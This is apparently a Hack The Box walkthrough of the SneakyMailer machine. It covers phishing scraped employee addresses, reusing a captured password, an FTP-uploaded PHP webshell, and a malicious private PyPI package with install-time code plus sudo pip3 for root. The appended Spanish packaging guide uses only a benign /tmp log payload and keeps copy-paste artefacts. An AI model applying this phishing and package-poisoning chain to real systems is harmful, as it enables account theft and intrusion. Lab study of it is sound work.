# ⚡ SecLabs Playbook: SneakyMailer

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **SneakyMailer** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `SneakyMailer` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Phishing + FTP Upload PHP Webshell to dev vhost |
| **Escalation Path** | Malicious PyPI Package + sudo pip3 |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Phishing + FTP Upload PHP Webshell to dev vhost |
| **04** | **Privilege Escalation** | Malicious PyPI Package + sudo pip3 |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

| Field | Detail |
| --- | --- |
| Name | SneakyMailer |
| OS | Linux (Debian) |
| Difficulty | Medium |
| CVE | N/A |
| Initial Access | Phishing + FTP Upload PHP Webshell |
| Privilege Escalation | Malicious PyPI Package + sudo pip3 |

---

## Reconnaissance

An Nmap scan reveals 7 open TCP ports including FTP (21), SSH (22), SMTP (25), HTTP (80), IMAP (143/993), and a secondary HTTP service on port 8080. The web application on port 80 hosts a company website at `sneakycorp.htb`.

![step_01.png](./images/step_01.png)

## Enumeration

The `/team.php` page lists 57 employee email addresses. These become the target list for a phishing campaign.

![step_02.png](./images/step_02.png)

## Exploitation

A phishing email containing a link pointing back to the attacker's machine is sent to all 57 addresses via SMTP. The user `paulbyrd@sneakymailer.htb` clicks the link and submits credentials back to the attacker's listener.

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

Using Paul Byrd's captured credentials, access to the IMAP mailbox reveals the developer account password: `m^AsY7vTKVT+dV1{WOU%@NaHkUAId3]C`.

![step_05.png](./images/step_05.png)

The developer credentials grant FTP access. Files uploaded via FTP are served through `http://dev.sneakycorp.htb/`. Uploading a PHP reverse shell to the FTP server provides code execution.

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

The web server runs as `www-data`, giving initial foothold on the system.

![step_08.png](./images/step_08.png)

## Lateral Movement

Port 8080 hosts a private PyPI server at `pypi.sneakycorp.htb` (pypiserver). This is a Python package repository used internally.

![step_09.png](./images/step_09.png)

The PyPI server runs as the `low` user. By crafting a malicious Python package with code execution in `setup.py` and uploading it to the private PyPI server, a reverse shell is obtained as `low` when the package is installed.

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

### Phase 5: Proof of Compromise & Flag Capture

#### User Proof Flag Verification

![step_15.png](./images/step_15.png)

## Privilege Escalation

Running `sudo -l` as `low` reveals that `/usr/bin/pip3` can be executed as root without a password. This is a well-known GTFOBins vector.

![step_16.png](./images/step_16.png)

Using the `sudo pip3 install` technique from GTFOBins, a malicious package with a reverse shell in `setup.py` is installed as root, granting a root shell.

#### Root / System Proof Flag Verification

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

> 
> 
> 
> # PyPI privado (pypiserver) – Empaquetado, subida e instalación (PoC benigna)
> 
> ## 1) Estructura de directorios
> 
> Creamos el paquete `revshell` (nombre de ejemplo). La estructura mínima:
> 
> ```
> arduino
> CopiarEditar
> revshell
> ├── README.md
> ├── revshell
> │   └── __init__.py
> ├── setup.cfg
> └── setup.py
> 
> ```
> 
> - `revshell/__init__.py`: puede estar vacío; su presencia hace que `revshell` sea un paquete importable.
> - `README.md`: documentación (puede estar vacío en el lab).
> - `setup.cfg`: opcional; en este ejercicio puede quedar vacío.
> - `setup.py`: lógica de empaquetado. Aquí **solo** añadiremos un efecto **benigno** para verificar la ejecución durante la instalación desde *sdist*.
> 
> ## 2) Contenido de los ficheros
> 
> ### `revshell/__init__.py`
> 
> ```python
> python
> CopiarEditar
> # Puede estar vacío. Sirve para que 'revshell' sea un paquete válido.
> 
> ```
> 
> ### `README.md`
> 
> ```markdown
> md
> CopiarEditar
> # revshell (benign PoC)
> Package used to test private PyPI supply chain in a lab. Writes a log to /tmp on build/install from sdist.
> 
> ```
> 
> ### `setup.cfg` (opcional; puede ir vacío)
> 
> ```
> ini
> CopiarEditar
> # Opcional. En este lab no es necesario especificar metadata aquí.
> 
> ```
> 
> ### `setup.py` (PoC **benigna**)
> 
> > Nota: para que el efecto se ejecute con pip moderno, que suele construir un wheel desde el sdist antes de instalar, colocamos un efecto “top-level” que se ejecuta al construir el paquete (y, por tanto, antes de crear el wheel). El efecto es inocuo: escribir un log en /tmp.
> > 
> 
> ```python
> python
> CopiarEditar
> from setuptools import setup
> 
> # --- Benign PoC: efecto 'top-level' ---
> # Se ejecuta cuando se construye el paquete desde sdist (p. ej., pip --no-binary :all:)
> try:
>     with open("/tmp/revshell_poc.log", "w") as f:
>         f.write("hello from revshell benign PoC\n")
> except Exception:
>     # No interrumpir la construcción si /tmp no es escribible
>     pass
> 
> # Llamada estándar a setup()
> setup(
>     name="revshell",
>     version="0.0.1",
>     description="Benign PoC for private PyPI supply-chain testing",
>     author="your-name",
>     packages=["revshell"],
>     zip_safe=False,
> )
> 
> ```
> 
> > Por qué no usamos cmdclass={'install': ...} aquí: con pip moderno (PEP 517/518) habitualmente se construye un wheel y luego se instala el wheel; eso no dispara el cmdclass de install. En cambio, el código top-level sí corre al construir el wheel desde el sdist. Para forzar este camino, instalaremos con --no-binary :all:.
> > 
> 
> ## 3) Construcción del paquete (solo sdist)
> 
> Construimos **solo** el *source distribution* (sdist), evitando subir wheels para este laboratorio.
> 
> ```bash
> bash
> CopiarEditar
> cd revshell
> python3 setup.py sdist
> # Salida esperada: crea dist/revshell-0.0.1.tar.gz
> ls -l dist/
> 
> ```
> 
> Ejemplo de salida resumida:
> 
> ```
> CopiarEditar
> dist/
> └── revshell-0.0.1.tar.gz
> 
> ```
> 
> ## 4) Preparar entorno para subir (Twine en venv)
> 
> En Kali (y otras distros) el Python del sistema está “externally managed” (PEP 668). Usa un **venv**:
> 
> ```bash
> bash
> CopiarEditar
> sudo apt update && sudo apt install -y python3-venv
> python3 -m venv ~/.venvs/pypi
> source ~/.venvs/pypi/bin/activate
> 
> python -m pip install --upgrade pip setuptools wheel twine build
> 
> ```
> 
> > Para salir del venv: deactivate.
> > 
> 
> ## 5) Configurar autenticación: `~/.pypirc`
> 
> Crea `~/.pypirc` con el nombre de repositorio que quieras (ej. `sneaky`). **La sección debe coincidir con el `-r sneaky`.**
> 
> ```
> ini
> CopiarEditar
> [distutils]
> index-servers =
>     sneaky
> 
> [sneaky]
> repository: http://pypi.sneakycorp.htb:8080
> username: pypi
> password: <PASSWORD_DEL_LAB>
> 
> ```
> 
> > ⚠️ Guardar credenciales en texto plano solo en entornos de laboratorio.
> > 
> 
> Asegura la resolución DNS del host del lab:
> 
> ```bash
> bash
> CopiarEditar
> echo "IP_DEL_OBJETIVO  pypi.sneakycorp.htb" | sudo tee -a /etc/hosts
> 
> ```
> 
> ## 6) Subida al PyPI privado (pypiserver)
> 
> Con el venv activado:
> 
> ```bash
> bash
> CopiarEditar
> # Desde el directorio que contiene 'dist/revshell-0.0.1.tar.gz'
> twine upload -r sneaky --skip-existing dist/*.tar.gz
> 
> ```
> 
> Alternativa sin `.pypirc` (pasando URL y credenciales):
> 
> ```bash
> bash
> CopiarEditar
> twine upload \
>   --repository-url http://pypi.sneakycorp.htb:8080 \
>   -u pypi -p '<PASSWORD_DEL_LAB>' \
>   dist/*.tar.gz
> 
> ```
> 
> Comprobación básica de que el índice requiere auth y lista el paquete:
> 
> ```bash
> bash
> CopiarEditar
> # Sin auth (debería devolver 401):
> curl -i http://pypi.sneakycorp.htb:8080/simple/
> 
> # Con Basic Auth:
> curl -u 'pypi:<PASSWORD_DEL_LAB>' http://pypi.sneakycorp.htb:8080/simple/
> curl -u 'pypi:<PASSWORD_DEL_LAB>' http://pypi.sneakycorp.htb:8080/simple/revshell/
> 
> ```
> 
> Si ves un enlace a `revshell-0.0.1.tar.gz`, la subida fue correcta.
> 
> ## 7) Instalación desde el índice (forzando sdist)
> 
> Para que el **código top-level** de `setup.py` se ejecute (escritura en `/tmp`), obliga a `pip` a compilar desde *sdist*:
> 
> ```bash
> bash
> CopiarEditar
> python3 -m pip install \
>   --no-binary :all: \
>   --index-url http://pypi:<PASSWORD_DEL_LAB>@pypi.sneakycorp.htb:8080/simple/ \
>   --trusted-host pypi.sneakycorp.htb \
>   revshell==0.0.1
> 
> ```
> 
> Verifica el efecto benigno en la máquina que hizo la instalación:
> 
> ```bash
> bash
> CopiarEditar
> ls -l /tmp/revshell_poc.log
> cat /tmp/revshell_poc.log
> # Debe contener: hello from revshell benign PoC
> 
> ```
> 
> > Si la máquina objetivo (del lab) es quien realiza la instalación automáticamente desde ese índice, deja preparado el paquete en el servidor; cuando el consumidor lo instale desde sdist, generará el log.
> > 
> 
> ## 8) Solución de problemas
> 
> - **`error: invalid command 'upload'`**
>     
>     El subcomando `upload` de `setup.py` fue eliminado. Siempre sube con **Twine**.
>     
> - **PEP 668 / “externally-managed-environment”**
>     
>     Instala herramientas de empaquetado en **venv**: `python3 -m venv ~/.venvs/pypi && source ~/.venvs/pypi/bin/activate`.
>     
> - **401/403 al listar o subir**
>     
>     Usa Basic Auth. Para subir, la URL debe ser la **raíz** del repo (p. ej., `http://pypi.sneakycorp.htb:8080`), no `/simple/`.
>     
> - **No se ejecuta `setup.py`**
>     
>     Se instaló un **wheel**. Fuerza *sdist* con `--no-binary :all:` y sube únicamente el `.tar.gz`.
>     
> - **El paquete no aparece en `/simple/`**
>     
>     Verifica que `packages=["revshell"]` coincide con el nombre del directorio del paquete; confirma versión/nombre; y que la subida devolvió 200/201.
>     
> 
> ---
> 
> ## Nota ética y de seguridad
> 
> Este procedimiento está descrito con una **PoC benigna** (solo escribe un fichero en `/tmp`) para estudiar **cadenas de suministro** en entornos de laboratorio (CTF/HTB). No incluyas ni ejecutes cargas útiles maliciosas. Respeta siempre el alcance del lab y la legalidad.
>

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Phishing + FTP Upload PHP Webshell to dev vhost** | Enforce `anonymous_enable=NO` in `/etc/vsftpd.conf` and isolate file transfer services. | `ftp -n $TARGET_IP <<< 'user anonymous' 2>&1 | grep -i 'Login incorrect'` |
| **Malicious PyPI Package + sudo pip3** | Remove unrestricted sudo rules, strip SUID bits (`chmod u-s`), and mandate password re-authentication. | `sudo -l -U target_user 2>&1 | grep -E '(NOPASSWD|ALL)' || echo 'SECURE: No unauthorized sudo privileges'` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Phishing + FTP Upload PHP Webshell to dev vhost) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Malicious PyPI Package + sudo pip3) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
